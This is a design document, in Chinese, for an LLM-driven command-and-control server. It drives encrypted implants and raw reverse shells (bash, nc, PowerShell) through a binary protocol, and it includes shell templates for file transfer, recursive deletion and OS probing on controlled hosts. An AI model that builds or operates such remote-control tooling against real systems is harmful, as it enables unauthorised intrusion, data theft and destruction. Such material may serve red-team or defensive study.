# C2Agent 系统设计文档

> 状态：**已定稿**
> 范围：以 **Go** 编写的控制端（C2），同时支持两类受控端：
> **A. 原生协议 Agent**（`remote/remote-c`、`remote/remote-go`、`remote/remote-py`）与
> **B. 反弹 Shell Bot**（裸 shell 直连）。
> 两类受控端**独立配置、独立监听、并存运行**，用户按实际情况选择。

---

## 0. 修订记录

| 版本 | 日期 | 说明 |
| ---- | ---- | ---- |
| v0.1 | 2026-09-26 | 初稿：整合早期两版 Python 实验（二进制协议 + 反弹 Shell），控制端改为 Go，支持双受控端并存；LLM 采用原生 Tool/Function Calling |
| v0.2 | 2026-09-26 | 完善：每 Agent 支持**多会话**（会话彼此独立）；同一 Agent 的指令以**线性队列**下发执行并回传对应会话；**排队等待不超时、执行中受超时限制** |
| v0.3 | 2026-09-26 | 技术选型：LLM 使用官方库 **`github.com/openai/openai-go`** |
| v0.4 | 2026-09-26 | **去除 Wails**（依赖 CGO/webview，阻碍交叉编译）；前端回归 **headless HTTP + SSE + `go:embed`**，保证 `CGO_ENABLED=0` 跨平台交叉编译 |
| v0.5 | 2026-09-26 | 项目更名为 **C2Agent**（module `c2agent`、产物 `c2agent`、shell marker `__C2AGENT_<hex>__`） |
| v0.6 | 2026-09-26 | `read_file` 整文件读取截断上限由 50000 调整为 **51200 字符**（同步改 `remote/` 常量）；明确复用策略：`remote/` **仅允许常量/参数级微调，协议与核心流程不变** |
| v0.7 | 2026-09-26 | 统一两类受控端下载落盘逻辑：一律 `dl_temp_dir/<basename(srcPath)>`，**重名覆盖**，失败删半成品 |
| v1.0 | 2026-09-26 | 16 项审核点全部确认，设计**定稿**，进入编码 |
| v1.1 | 2026-10-09 | 加密升级：Native 链路的 ChaCha20 key+nonce 改为**由握手 nonce 逐连接派生**（一次一密），双向以 `dir` 标记隔离；握手报文格式不变、硬切不保留旧静态方案（§5.2 / §11.3）|
| v1.2 | 2026-11-20 | 注册 ACK：C2 在 `register_confirm` 后回 `register_ack(0x87)`，下发 `heartbeat_interval_sec` / `cmd_timeout`；受控端删除本地配置/CLI 中的这两项，改为握手后带锁实时替换运行时参数。心跳基准取 `native.heartbeat_timeout_sec`，受控端间隔为 `ceil(2/3 × 基准)`（§5.2 / §7.1）|

---

## 1. 设计目标

系统由 **Go 控制端**与两类受控端组成，实现：

1. **控制端**：单一 Go 二进制，跨平台（Windows/Linux/macOS），部署简单。
2. **双受控端并存**：同一 C2 进程可同时监听
   - 原生协议端口（对接 `remote-c` / `remote-go` / `remote-py`，二进制协议 + ChaCha20 加密）；
   - 反弹 Shell 端口（对接裸 shell，明文行协议 + marker 定界）。
   两类 Agent 进入同一注册表，对上层会话/UI 呈现一致的操作体验，但**连接配置相互独立**。
3. **LLM 驱动**：通过 OpenAI 兼容 API 的 **原生 Tool / Function Calling** 让模型决策并下发动作，
   结果回灌模型续轮。
4. **多 Agent + 多会话**：每个 Agent 可挂多个**彼此独立**的会话（各自历史/轮数/授权/停止）；
   同一 Agent 的指令以**每 Agent 一条线性队列**串行下发，结果回传**发起它的会话**；不同 Agent 队列独立、可并发。
5. **队列超时语义**：指令在队列中**排队等待不受超时限制**；**开始执行后才受 `cmd_timeout` 限制**。
6. **CLI + Web 双模式**：交互式 CLI 与浏览器 Web 面板（HTTP + SSE + `go:embed` 内嵌前端；多会话标签、流式对话、会话管理、文件管理器、授权弹窗、Agent 切换）。
   LLM 调用统一使用官方库 **`github.com/openai/openai-go`**。
7. **协议一致**：`remote/` 受控端的**协议报文格式、编解码、调度等主流程**与控制端逐字节兼容；
   允许常量/参数级微调（如 `READ_FILE_LIMIT = 51200`）。Native 握手与 ChaCha20 的 key/nonce
   采用逐连接派生（一次一密，见 §5.2），控制端与三个受控端保持一致。

**非目标**：不提供受控端本地 UI（受控端永远无头）；不做生产级抗审查。

### 1.1 技术选型

| 领域 | 选型 | 说明 |
| ---- | ---- | ---- |
| 语言 | **Go 1.22+** | 控制端单一二进制；受控端为 C / Go / Python |
| LLM SDK | **`github.com/openai/openai-go`（官方库）** | 流式 chat completions + tools；`option.WithBaseURL` 兼容任意 OpenAI 兼容端点 |
| Web 前端 | **net/http + SSE + `go:embed`** | 纯 Go、零 CGO；浏览器访问，可 `CGO_ENABLED=0` 交叉编译 |
| 二进制协议 | 自实现（`internal/protocol` + `internal/crypto`） | 与 `remote/` 受控端逐字节兼容 |
| CLI | 标准库 `flag` + `bufio` | 无额外依赖 |

> **交叉编译约束**：全部依赖纯 Go、**不引入 CGO**。使用
> `CGO_ENABLED=0 GOOS=... GOARCH=... go build` 即可产出 Windows / Linux / macOS（amd64/arm64）
> 单文件二进制；前端以 `go:embed` 编译进二进制，无需外部资源文件。

---

## 2. 术语

| 术语 | 含义 |
| ---- | ---- |
| C2 / 控制端 | Go 编写的控制程序（本项目核心） |
| Agent / 受控端 | 被控主机上的执行体，分 Native 与 Shell 两类 |
| Native Agent | 运行 `remote-c`/`remote-py`、使用二进制协议的受控端 |
| Shell Bot | 裸反弹 shell（bash/nc/powershell 等），无本地程序 |
| Backend | Go 侧对某类受控端的抽象，屏蔽协议差异 |
| 会话 | 绑定到某 Agent 的一段独立 LLM 对话（历史/轮数/授权/停止均独立）；一个 Agent 可有多个会话 |
| 指令队列 | 每 Agent 一条 FIFO 队列，串行化该 Agent 上的命令/文件传输；不同 Agent 队列独立 |
| Job | 入队的一个待执行操作（动作/上传/下载/关闭/直连命令），携带来源会话与结果通道 |
| Tool Call | OpenAI tools API 返回的结构化动作调用 |
| 轮次 | 一次「LLM 生成 → 动作执行 → 结果回灌」循环 |

---

## 3. 总体架构

### 3.1 组件图

```
┌──────────────────────────────── C2（Go 单一进程）────────────────────────────────┐
│                                                                                │
│  ┌────────────┐    ┌──────────────┐    ┌──────────────┐    ┌────────────────┐  │
│  │  CLI       │    │  Web (HTTP)  │    │ LLM Client   │    │  Tool Schema   │  │
│  │  loop      │◄──►│  + SSE +     │◄──►│ openai-go    │    │  (actions →    │  │
│  │            │    │  embed UI    │    │ (official)   │    │   functions)   │  │
│  └─────┬──────┘    └──────┬───────┘    └──────┬───────┘    └────────┬───────┘  │
│        │                  │                   │                     │          │
│        └────────┬─────────┴───────────────────┴─────────────────────┘          │
│                 │                                                              │
│         ┌───────▼────────────────────────────────────────────┐                 │
│         │   Engine（多会话编排 / 授权 / 轮数 / 事件广播）        │                 │
│         │   per-Agent: [ 会话A goroutine | 会话B | ... ]        │                 │
│         │   各会话独立历史 / 轮数 / 授权 / 停止                  │                 │
│         └───────┬────────────────────────────────────────────┘                 │
│                 │  Job 入队（携带 source session + result chan）               │
│         ┌───────▼───────────┐        ┌──────────────────────────┐              │
│         │   AgentRegistry   │        │   Command / Policy       │              │
│         │  统一 Agent 视图   │        │  动作定义·风险·安全检查   │              │
│         │  每 Agent 一条     │        └──────────────────────────┘              │
│         │  线性指令队列 +    │                                                  │
│         │  dispatcher       │                                                  │
│         └───────┬───────────┘                                                  │
│                 │                                                              │
│     ┌───────────┴─────────────┐                                               │
│     │       Backend 抽象       │                                               │
│     ├──────────────┬──────────┤                                               │
│     │ NativeBackend│ ShellBack│                                               │
│     └──────┬───────┴────┬─────┘                                               │
│            │            │                                                     │
│     ┌──────▼─────┐ ┌────▼──────┐                                              │
│     │NativeServer│ │ShellServer│   ← 两个独立 TCP 监听 / 独立配置              │
│     │ :8881      │ │ :8882     │                                              │
│     └──────┬─────┘ └────┬──────┘                                              │
└────────────┼────────────┼──────────────────────────────────────────────────── ┘
             │ 二进制协议  │ 明文行协议 + echo marker
             │ + ChaCha20 │
      ┌──────▼─────┐ ┌────▼──────────────────┐
      │ Native     │ │ 裸反弹 Shell          │
      │ Agent      │ │ (bash/nc/powershell)  │
      │ (remote-c/ │ │                       │
      │  remote-py)│ │                       │
      └────────────┘ └───────────────────────┘
```

### 3.2 两类受控端对照

| 维度 | A. Native Agent | B. Shell Bot |
| ---- | --------------- | ------------ |
| 受控端程序 | `remote-c` 或 `remote-py` | 无（裸 shell） |
| 传输 | 二进制包（16B 头 + TLV） | 明文文本行 |
| 加密 | 认证后 ChaCha20 全流量 | 无 |
| 鉴权 | 挑战-响应（sha256(nonce+token)） | 无（连接即可） |
| 在线判定 | 心跳 + watchdog | 连接存在即在线 |
| 编号 | 由 Agent 上报 `agent_id` | C2 分配 `BOT-XXX` |
| OS | Agent 上报 | C2 探测（uname/powershell/sw_vers） |
| 动作执行 | 数值 cmd 码 → 本地文件/Shell | 动作 → 单条 shell 命令字符串 |
| 文件传输 | 1024B 二进制数据包 | base64 拼进单条 shell 指令 |
| 适用场景 | 可部署执行体、需加密与稳定传输 | 已获得 shell、追求"零落地" |

两类受控端**互不干扰**：各自独立监听端口、独立配置项、独立连接生命周期；
用户在 Web 面板 / CLI 中统一看到并切换，C2 按 Agent 的 `Kind` 自动选择 Backend。

### 3.3 数据流（一次 LLM 工具调用）

```
用户消息 ──► Engine(该会话的 goroutine) ──► LLM(带 tools)
                                        │
                          assistant.tool_calls[] (可能流式)
                                        │
                     ┌──────────────────┴──────────────────┐
                     │ 逐 tool_call:                        │
                     │  · 安全检查（exec_cmd / 生成命令）    │
                     │  · 授权判定（按 auth_mode）           │
                     │  · 封装 Job{来源会话, 结果通道}        │
                     │  · 入该 Agent 线性指令队列（排队不超时）│
                     │  · 等待本 Job 结果（执行中受超时）     │
                     │  · 结果写入本会话（role=tool）         │
                     └──────────────────┬──────────────────┘
                                        │
                     回灌 LLM 续轮（受本会话 round_limit 约束）
                                        │
                        无 tool_calls → 结束本轮，等待用户

说明：同一 Agent 的多个会话可同时思考（LLM 调用并发），
      但它们产生的 Job 在该 Agent 的队列中 FIFO 串行执行；
      执行结果只回传给发起该 Job 的会话，互不串扰。
```

---

## 4. 项目结构（Go）

```
C2Agent/
├── design.md                     # 本文档
├── go.mod                        # module c2agent（Go 1.22+；依赖 openai-go，纯 Go 无 CGO）
├── README.md
├── config.example.json           # C2 配置示例（含两类受控端）
├── cmd/
│   └── c2agent/
│       └── main.go               # 入口：--mode cli|web --config
├── internal/
│   ├── config/
│   │   └── config.go             # 配置加载/校验/默认值
│   ├── protocol/
│   │   ├── constants.go          # cmd 码、TLV、包头常量
│   │   ├── codec.go              # 头/TLV/请求/响应/数据包编解码
│   │   └── reader.go             # 流式 PacketReader（半包/粘包）
│   ├── crypto/
│   │   └── chacha20.go           # ChaCha20 + EncryptedConn
│   ├── agent/
│   │   ├── agent.go              # Agent 模型（传输层）+ Backend 接口
│   │   ├── queue.go              # 每 Agent 线性指令队列 Job + dispatcher
│   │   ├── registry.go           # Registry（RWMutex、active、事件）
│   │   ├── native/
│   │   │   ├── server.go         # TCP 监听 + 握手 + 读循环
│   │   │   └── backend.go        # forward / control / upload / download
│   │   └── shell/
│   │       ├── server.go         # TCP 监听 + OS 探测 + 行读取
│   │       ├── backend.go        # 请求状态机 + 输出缓冲
│   │       ├── backend_transfer.go # 上传/下载/大小校验
│   │       ├── backend_edit.go   # edit_file 流程
│   │       ├── backend_response.go # 哨兵/base64 响应解析
│   │       ├── shellcmd.go       # 常量/target/引号/finish
│   │       ├── shellcmd_powershell.go # PowerShell 脚本构造
│   │       ├── shellcmd_actions.go # 动作 → shell 命令
│   │       ├── shellcmd_transfer.go # 分块传输/编辑命令
│   │       ├── shellcmd_parse.go # 列表/响应/编辑解析
│   │       └── shellcmd_path.go  # 远端路径与包含检查
│   ├── command/
│   │   └── command.go            # 动作用表：名称/参数/风险/安全检查
│   ├── limits/
│   │   └── limits.go             # 输出上限/截断标记/行范围公共常量
│   ├── llm/
│   │   └── client.go             # OpenAI 兼容客户端（stream+tools，含 tools schema 生成）
│   ├── engine/
│   │   ├── engine.go             # Engine：会话集合 + 授权/轮数 + 每 Agent 活动会话
│   │   ├── session.go            # Session 模型 + 会话循环（授权/轮数/工具执行）
│   │   └── events.go             # 订阅广播（SSE 事件，带 session+agent）
│   ├── fileserver/
│   │   └── fileserver.go         # 可选静态文件服务器（目录列表/Range 下载/防穿越）
│   ├── web/
│   │   ├── server.go             # 路由 + 配置/JSON 辅助
│   │   ├── middleware.go         # origin guard
│   │   ├── handlers_agent.go     # Agent/配置/直连命令
│   │   ├── handlers_session.go   # 会话/SSE/授权
│   │   ├── handlers_files.go     # 文件管理 API
│   │   └── ui/                   # go:embed 内嵌前端静态资源
│   │       └── index.html
│   └── cli/
│       └── cli.go                # 交互式命令行
├── remote/                       # 受控端
│   ├── remote-c/                 # C 受控端
│   ├── remote-go/                # Go 受控端（独立 module）
│   ├── remote-py/                # Python 受控端
│   └── common/                   # Python 共享协议/加密
└── build/
    ├── build_all.sh              # 一次产出全部目标（控制端 + Go 受控端）
    └── build_all.bat
```

> Go module 名为 `c2agent`；如需发布可改为 `github.com/<user>/c2agent`。

---

## 5. 受控端 A：原生协议 Agent（`remote/`）

### 5.1 二进制协议（与 `remote/` 受控端**逐字节兼容**）

**包头（固定 16 字节）**

| 偏移 | 长度 | 字段 | 说明 |
| ---- | ---- | ---- | ---- |
| 0 | 8 | `request_id` | uint64 LE，请求唯一标识，响应原样回填 |
| 8 | 4 | `body_len` | uint32 LE，包身字节数（0 表示无包身） |
| 12 | 3 | `reserved` | 置 0 |
| 15 | 1 | `cmd` / `end_flag` | 动作码 / 控制码 / 数据包结束标记 |

**包身**
- 请求（C2→Agent）：TLV 链，`uint32 LE length + UTF-8 data` × N。
- 响应（Agent→C2）：单一 UTF-8 字符串（不切分）。
- 数据包（文件传输）：原始字节（二进制安全）。

**动作指令码**（与 `common/protocol.py` 一致）

| cmd | 名称 | 参数顺序 |
| --- | ---- | -------- |
| 0x01 | list_dir | `path` |
| 0x02 | make_dir | `path` |
| 0x03 | delete_dir | `path` |
| 0x04 | rename_dir | `path`,`new_name` |
| 0x05 | read_file | `path`,`start_line`,`end_line` |
| 0x06 | write_file | `path`,`content` |
| 0x07 | delete_file | `path` |
| 0x08 | edit_file | `path`,`old_text`,`new_text` |
| 0x09 | rename_file | `path`,`new_name` |
| 0x0A | copy | `src`,`dest` |
| 0x0B | move | `src`,`dest` |
| 0x0C | upload | `dest_path` |
| 0x0D | download | `src_path` |
| 0x0E | create_file | `path` |
| 0x0F | get_cwd | （无） |
| 0x10 | exec_cmd | `command` |

**控制指令码**

| cmd | 方向 | 名称 | 包身 |
| --- | ---- | ---- | ---- |
| 0x80 | Agent→C2 | register | `nonce`（仅随机串） |
| 0x81 | C2→Agent | register_response | `sha256(nonce+token)` 十六进制 |
| 0x82 | Agent→C2 | heartbeat | `timestamp` |
| 0x83 | C2→Agent | heartbeat_ack | `timestamp` |
| 0x84 | 双向 | disconnect | `reason` |
| 0x85 | C2→Agent | shutdown | `reason` |
| 0x86 | Agent→C2 | register_confirm | `agent_id`,`hostname`,`os`（已加密） |
| 0x87 | C2→Agent | register_ack | `heartbeat_interval_sec`,`cmd_timeout`（已加密） |

- `read_file` 整文件读取截断至 **51200 字符**（50 KiB）；行范围最多 **512 行**。该限制在受控端强制：
  `remote/remote-c`（`agent.h` 的 `READ_FILE_LIMIT`）与 `remote/remote-py`
  （`local_executor.py` 的 `f.read(51200)`）保持一致；
  超长文件由 LLM 用 `start_line`/`end_line` 分段读取。
- 所有动作的单次输出上限为 **8 MiB**（C2 与三端受控端双重限制）；超出部分截断并附加标记。
- 数据包 `DATA_CHUNK_SIZE = 1024`，`end_flag`：0=续传，1=末包。
- 单个包体上限 **32 MiB**（`MaxBodyLen`）；超限视为协议异常并断开连接（防御畸形 `body_len`）。

### 5.2 注册握手与加密

```
Agent                                C2(Go)
  │── register(req=1, nonce) ────────►│  仅随机 nonce，不含身份
  │◀─ register_response(req=1,digest)─│  digest = sha256(nonce+token)
  │  本地校验 sha256(nonce+token)==digest? 否则断开
  │── register_confirm(req=2, ───────►│  ★已用 ChaCha20 加密（Agent→C2 第一段）
  │   agent_id,hostname,os)           │
  │◀─ register_ack(req=0, ────────────│  ★已加密（C2→Agent 第一段）
  │   hb_interval,cmd_timeout)        │  → Registry.Register
  │═══ 此后全字节流 ChaCha20 加密 ════│
```

- 密钥与 nonce 均由**握手 nonce + token** 派生（两端本地计算，不上线）：
  - `key(dir) = SHA-256(nonce ‖ token ‖ nonce ‖ dir)`（32 字节，取满）；
  - `nonce(dir) = SHA-256(token ‖ nonce ‖ token ‖ dir)[0:12]`（12 字节，截取）。
  - `dir` 为方向标记（`0x01`=C2→Agent，`0x02`=Agent→C2），保证双向不共用密钥流。
  - 握手 nonce 每连接随机，故**每条连接使用唯一的一组 key+nonce（一次一密）**。
- 加密作用于**整条字节流**（含包头/包身/数据包），接收端先解密再分帧；counter 在连接内连续自增。
- `register` / `register_response` 明文；`register_confirm` 与 `register_ack` 起（含）加密。
- `register_ack` 的 TLV 固定为 `[heartbeat_interval_sec, cmd_timeout]`：`cmd_timeout` 直接取
  `policy.cmd_timeout`；`heartbeat_interval_sec = ceil(2/3 × native.heartbeat_timeout_sec)`。
  受控端收到后在锁保护下替换运行时参数：命令在下一次执行、心跳在下一次周期读取新值。
- C2 侧 Go 需实现 `EncryptedConn`：包装 `net.Conn` 的 `Read`/`Write` 做流式加解密，
  并在 `_wait_confirm` 阶段使用同一个 rx 上下文（处理 confirm 与首个加密包 TCP 合并到达）。

### 5.3 文件传输

- **upload（C2→Agent）**：先发 `upload(dest_path)` 初始化包，再按 1024B 发送数据包，
  末包 `end_flag=1`，等待 Agent 最终响应（超时 60s）。
- **download（Agent→C2）**：发 `download(src_path)`；Agent 连续回数据包，
  C2 落盘到 `dl_temp_dir/<basename>`（重名覆盖），末包结束。
- 传输作为 Job 进入该 Agent 的线性指令队列（§7.5），与其他命令严格串行，避免协议交错。
- Go 实现要点：native server 读循环把数据包（`cmd`=0/1）推入 `data_queues[req_id]`（有界），
  非数据响应以 `("error", body)` 入队，供下载消费者抛错而非写入文件。

### 5.4 Go 侧实现要点

```go
// internal/protocol/constants.go
const (
    HeaderLen     = 16
    RequestIDOff  = 0    // uint64 LE
    BodyLenOff    = 8    // uint32 LE
    CmdOff        = 15   // uint8
    DataChunkSize = 1024
    ReadFileLimit = 51200
)

// internal/agent/native/backend.go（示意）
func (b *NativeBackend) Execute(ctx context.Context, action string, p map[string]any) (string, error) {
    code, ok := command.CodeFor(action)
    if !ok { return "", fmt.Errorf("unknown action: %s", action) }
    params := command.ParamsFor(action, p)     // 按固定顺序抽 TLV
    return b.forward(ctx, code, params)        // 由队列 dispatcher 串行调用；写锁保护字节流
}
```

---

## 6. 受控端 B：反弹 Shell Bot（裸 shell 直连）

### 6.1 明文行协议 + marker 定界

裸 shell 无协议，C2 以**随机 marker** 定界每次回复：

```
C2    -> shell:   ls -la /home/user
                  echo __C2AGENT_4f9a2b__
shell -> C2:      <交互式回显，若有>
                  drwxr-xr-x ... .
                  __C2AGENT_4f9a2b__
                  <下一个提示符>
```

- 每连接生成一个随机 marker（如 `__C2AGENT_<hex>__`）。
- 命令必须**单行**（换行合并为空格）。
- 读到 marker 行即视为本次响应结束；剥离交互回显、marker-echo 行、shell 提示符。
- **线性调度**：一个 Bot 同时只跑一条命令；忙时新请求直接拒绝（`agent busy`）。

### 6.2 OS 探测与编号

连接建立后立即探测（首个命中即停）：

| 探测 | 命令 | 关键词 | 结果 |
| ---- | ---- | ------ | ---- |
| 1 | `uname -s` | linux | Linux |
| 2 | `powershell -NoProfile -Command [Environment]::OSVersion.VersionString` | windows | Windows |
| 3 | `sw_vers` | macos | macOS |

随后执行 `hostname` 填充主机名；C2 分配 `BOT-001`、`BOT-002`… 编号。

### 6.3 动作 → Shell 命令（按 OS）

所有 LLM 动作转为**单条 shell 命令**。

- `get_cwd`：`pwd` / `powershell "(Get-Location).Path"`
- `list_dir`：`ls -la` / PowerShell `Get-ChildItem` 表格
- `read_file`：`cat` / `sed -n` / Windows 取 base64 由 C2 解码
- `write_file`/upload：`printf '<b64>' | base64 -d > dest`（分段）/
  `[IO.File]::WriteAllBytes` + `AppendAllBytes`
- `delete`：`rm -rf` / `Remove-Item -Recurse -Force`
- `edit_file`：读取文件 → 按 `old_text`/`new_text` 精确替换（`old_text` 须唯一匹配，否则报错）→ base64 写回
- `exec_cmd`：原样命令（安全检查）
- Windows 一律构造**无 `$` 的 PowerShell 调用**，兼容 cmd 与 PowerShell 两种反弹。
- `list_dir` 输出由 C2 `format_listing` 归一化为 `DIR/FILE <size> <name>`。

### 6.4 分段流式文件传输（C2 驱动）

传输由 **C2 端循环控制**，受控端只接受单条指令按**指定偏移**读取/追加，因此两端内存
都有界，大文件不再受单条命令长度限制：

- **下载**：C2 先取文件大小（`wc -c < f` / `(Get-Item).Length`），再循环发
  「读取偏移 offset、长度 chunk 的一段并 base64 回传」指令：
  - POSIX：`tail -c +<offset+1> f | head -c <chunk> | base64`
  - Windows：`[IO.File]::OpenRead` → `Seek(offset)` → `Read(chunk)` → `ToBase64String`
  C2 逐段 base64 解码写入本地临时文件，校验总大小后原子重命名到 `dl_temp_dir/<basename>`。
- **上传**：C2 先建/清空远端目标（`truncateCreate`），再循环把本地 chunk base64 后
  以「解码并**追加**到目标」指令发送：
  - POSIX：`printf '%s' '<b64>' | base64 -d >> f`
  - Windows：`[IO.File]::Open(Append)` → `Write(FromBase64String('<b64>'))`
  全部写完并校验大小一致后，`mv` 原子重命名到目标；失败则删除临时文件。
- 分块：POSIX 32768B、Windows 4096B（编码后仍在内层 shell 命令行长度内）。
- **跨 OS 路径**：C2 可能与受控端异 OS，远端临时路径用受控端分隔符构造（不用 C2 的
  `filepath`）。路径含 `%name%` 变量模式时拒绝（cmd 无法安全转义）。
- **行范围读（Windows）**：`read_file` 带行号范围时用按字节偏移扫描定位起止行，再读取该区间并 base64 返回，
  保留原始换行；只缓存选中区间，行范围最多 512 行（POSIX 用 `sed`）。

### 6.5 在线与关闭

- **无心跳**：连接存在即在线；socket 关闭即从注册表移除。
- **shutdown**：向 shell 写入 `exit`；1 秒内未关闭则强制断开。成功仅表示请求已写入本地连接、
  本地 shutdown 流程完成，不表示对端已收到或执行。

---

## 7. 统一 Agent 抽象

### 7.1 Agent 模型

```go
type Kind string
const (
    KindNative Kind = "native" // 二进制协议
    KindShell  Kind = "shell"  // 反弹 shell
)

// Agent 是"传输层 + 执行层"的载体，不持有对话历史（历史在 Session 中）。
type Agent struct {
    ID          string
    Kind        Kind
    Hostname    string
    OS          string
    ConnectedAt time.Time
    LastHB      time.Time

    Backend Backend           // 协议差异屏蔽（Native / Shell）

    // 并发
    writeMu   sync.Mutex      // 字节级写串行（心跳/响应/数据包不交错）
    activeOps int32           // 正在执行的 Job 计数（watchdog 跳过忙碌 Agent）

    // 线性指令队列（每 Agent 一条，见 §7.5 / §10）
    jobs    chan *Job
    stop    chan struct{}
    stopped sync.Once
}

func (a *Agent) Enqueue(j *Job) error // 入队（等待不超时；Agent 下线则失败）
func (a *Agent) runDispatcher()       // 单 goroutine：逐 Job 执行，执行中受 cmd_timeout
```

### 7.2 Backend 接口

```go
package agent

type Backend interface {
    Kind() Kind
    // Execute 执行一个高层动作（名称与 tools schema 一致）
    Execute(ctx context.Context, action string, params map[string]any) (string, error)
    // Upload / Download 文件传输
    Upload(ctx context.Context, localPath, destPath string) (string, error)
    // Download：两类受控端统一落到 <destDir>/<basename(srcPath)>，已存在则覆盖
    Download(ctx context.Context, srcPath, destDir string) (string, error)
    // Shutdown 关闭受控端进程/连接；必须在有界时间内返回（不依赖对端响应）。
    // nil 仅表示请求已写入本地连接且本地流程完成，不表示远端确认。
    Shutdown(ctx context.Context) error
    // Close 关闭底层连接（watchdog / 主动断开）
    Close() error
}
```

- `NativeBackend`：转发数值 cmd、等待响应；错误分 `NetworkError`（超时/断连/协议异常）
  与业务错误（结果以 `Error:` 开头）。
- `ShellBackend`：`request()` 发送单行命令 + marker，等待定界回复；动作经 `shellcmd` 转换。
- **下载落盘统一规则（两类受控端一致）**：`Download(srcPath, destDir)` 一律写入
  `<destDir>/<basename(srcPath)>`，**重名直接覆盖**；`destDir` 缺省即 `dl_temp_dir`
  （配置空则程序工作目录 `downloads/`）。Native 端由数据包流式写盘，Shell 端取回 base64后解码写盘，
  **最终落盘路径与命名规则完全相同**。下载失败（超时/断连/源不存在）时删除半成品文件。

### 7.3 Registry

```go
type Registry struct {
    mu       sync.RWMutex
    agents   map[string]*Agent
    activeID string
    listeners []func(event string, a *Agent)
}
func (r *Registry) Register(a *Agent)   // 同 id 旧连接先关闭
func (r *Registry) Unregister(id string) // 若为 active，自动切到下一个并广播 active_changed
func (r *Registry) Get(id string) *Agent
func (r *Registry) List() []*Agent
func (r *Registry) SetActive(id string) bool
func (r *Registry) TouchHB(id string)
```

- 两类受控端均注册进同一 Registry，`Active` 指向当前操作的默认 Agent。
- `Register` 时为该 Agent 启动 `runDispatcher()`；`Unregister` 时关闭 `stop`：
  令所有排队/执行中的 Job 失败（`NetworkError`），唤醒下载消费者，并使各来源会话收到网络错误。
- Registry **不保存会话历史**；会话由 Engine 管理并按 `AgentID` 索引。

### 7.4 Session 模型（会话层，位于 Engine）

一个 Agent 可挂**多个彼此独立**的会话。每个会话拥有自己的对话历史、轮数计数、
授权等待、停止标志与运行任务；会话之间不共享任何可变状态。

```go
type SessionID string

type Phase string
const (
    PhaseIdle     Phase = "idle"
    PhaseLLM      Phase = "llm"
    PhaseExec     Phase = "exec"
    PhaseAuthWait Phase = "auth_wait"
)

type Session struct {
    ID        SessionID
    AgentID   string
    Title     string          // 由首条用户消息生成，便于 UI 展示
    CreatedAt time.Time

    mu        sync.Mutex
    history   []llm.Message   // 本会话独立历史
    phase     Phase
    iteration int             // 本会话 round 计数
    turn      int             // 单调递增（事件用）
    text      strings.Builder // 流式正文缓存
    pending   *Job            // 等待授权的动作
    stop      bool

    task      context.CancelFunc
}
```

Engine 维护：

```go
sessions      map[SessionID]*Session
agentIndex    map[string]map[SessionID]*Session // agent → 其全部会话
activeSession map[string]SessionID              // 每 Agent 当前活动会话（UI 默认）
```

- `NewSession(agentID)` / `CloseSession(id)` / `ListSessions(agentID)` / `SetActiveSession(agentID, id)`。
- 同一 Agent 的多个会话可**并发思考**（各自 goroutine 调用 LLM），互不阻塞。
- 会话的 `auth_mode` 为全局配置（可整体切换），但**授权等待是会话级**：
  多个会话可同时处于 `auth_wait`；Web 按会话分别弹窗，CLI 只处理当前活动会话。

### 7.5 指令队列（每 Agent 一条，线性执行）

```go
type JobType int
const (
    JobAction   JobType = iota // 动作指令
    JobUpload                  // 上传
    JobDownload                // 下载
    JobShutdown                // 关闭受控端
    JobDirect                  // CLI/Web 直连命令（不属任何会话）
)

type Job struct {
    ID         uint64
    Type       JobType
    SessionID  SessionID      // 来源会话；JobDirect 为空
    ToolCallID string         // LLM tool_call id（用于回填 tool 结果）
    Action     string         // 动作名（JobAction / JobDirect）
    Params     map[string]any

    LocalPath   string        // JobUpload 本地路径
    DestPath    string        // JobUpload 目标路径
    SrcPath     string        // JobDownload 远程路径
    DownloadDir string        // JobDownload 落盘目录

    ctx       context.Context
    cancel    context.CancelFunc
    cancelled atomic.Bool
    Result    chan JobResult  // 缓冲 1；执行结束投递
}

type JobResult struct {
    Output string
    Err    error
}
```

- **入队**：`agent.Enqueue(job)` 将 Job FIFO 投入 `jobs` channel；会话 goroutine 随后
  在 `job.Result` 上**无超时**等待。
- **出队**：Agent 的 `runDispatcher` 单 goroutine 取出队首 Job，调用 Backend 执行，
  结果投回 `job.Result`。同一 Agent 严格一次一个 Job，天然杜绝协议交错。
- **超时语义**（本次强化重点）：
  - **排队等待阶段不设超时**：Job 在 channel 中等待多久都有效，只受 Agent 下线/会话取消影响。
  - **执行阶段受超时**：dispatcher 在开始执行的瞬间用
    `context.WithTimeout(job.ctx, cmd_timeout)` 包裹 Backend 调用；超时后按
    `policy.timeout_action` 处理（见 §9.4）。
- **取消**：会话停止（Stop）或关闭时置 `job.cancelled`；尚未出队的 Job 被 dispatcher 跳过，
  正在执行的 Job 若 Backend 支持上下文取消则中断，否则等待其自然结束并丢弃结果。

---

## 8. LLM 与工具调用

### 8.1 工具定义（tools schema）

C2 将动作表编译为 OpenAI tools。每个动作一个 function：

```json
{
  "type": "function",
  "function": {
    "name": "exec_cmd",
    "description": "Execute a shell command on the target system and return its output.",
    "parameters": {
      "type": "object",
      "properties": {
        "command": {"type": "string", "description": "The shell command to run."}
      },
      "required": ["command"]
    }
  }
}
```

LLM 工具清单与参数（§5.1 线上协议动作表的子集）：

| action | 参数（required 加粗） |
| ------ | --------------------- |
| get_cwd | 无 |
| list_dir | **path**（可选，默认 `.`） |
| read_file | **path**, start_line, end_line |
| write_file | **path**, **content** |
| delete_file | **path** |
| delete_dir | **path** |
| make_dir | **path** |
| edit_file | **path**, **old_text**, **new_text**（精确片段替换；`old_text` 须唯一匹配，删除用空 `new_text`） |
| exec_cmd | **command** |

> `create_file`、`rename_file`、`rename_dir`、`copy`、`move` 仍保留在线上协议与操作员/Web 文件管理器中，
> 但不对 LLM 暴露（`command` 包中没有它们的 LLM 元数据）。

- 工具定义由 `llm/client.go`（`BuildTools`）从 `command` 包的 **LLM 可见动作表**自动生成，避免两处漂移。
- `system_prompt` 中 `{system_name}` 由 C2 按当前会话绑定 Agent 的 OS 替换；提示词不含 agent id/host。

### 8.2 会话循环

```go
// 每个 Session 一个 goroutine；sess 绑定 agentID。
for round := 0; round < cfg.RoundLimit; round++ {
    resp := llm.ChatStream(sess.history, tools, onContent) // 流式输出正文
    sess.history = append(sess.history, resp.Message)      // assistant（可能含 tool_calls）
    if len(resp.ToolCalls) == 0 { break }                  // 无动作 → 本轮结束

    for _, tc := range resp.ToolCalls {
        if sess.stopped() { return }
        action, params := tc.Name, parseArgs(tc.Arguments)
        if !command.CheckSafety(action, params) {
            appendTool(sess, tc.ID, "Error: blocked by safety check"); continue
        }
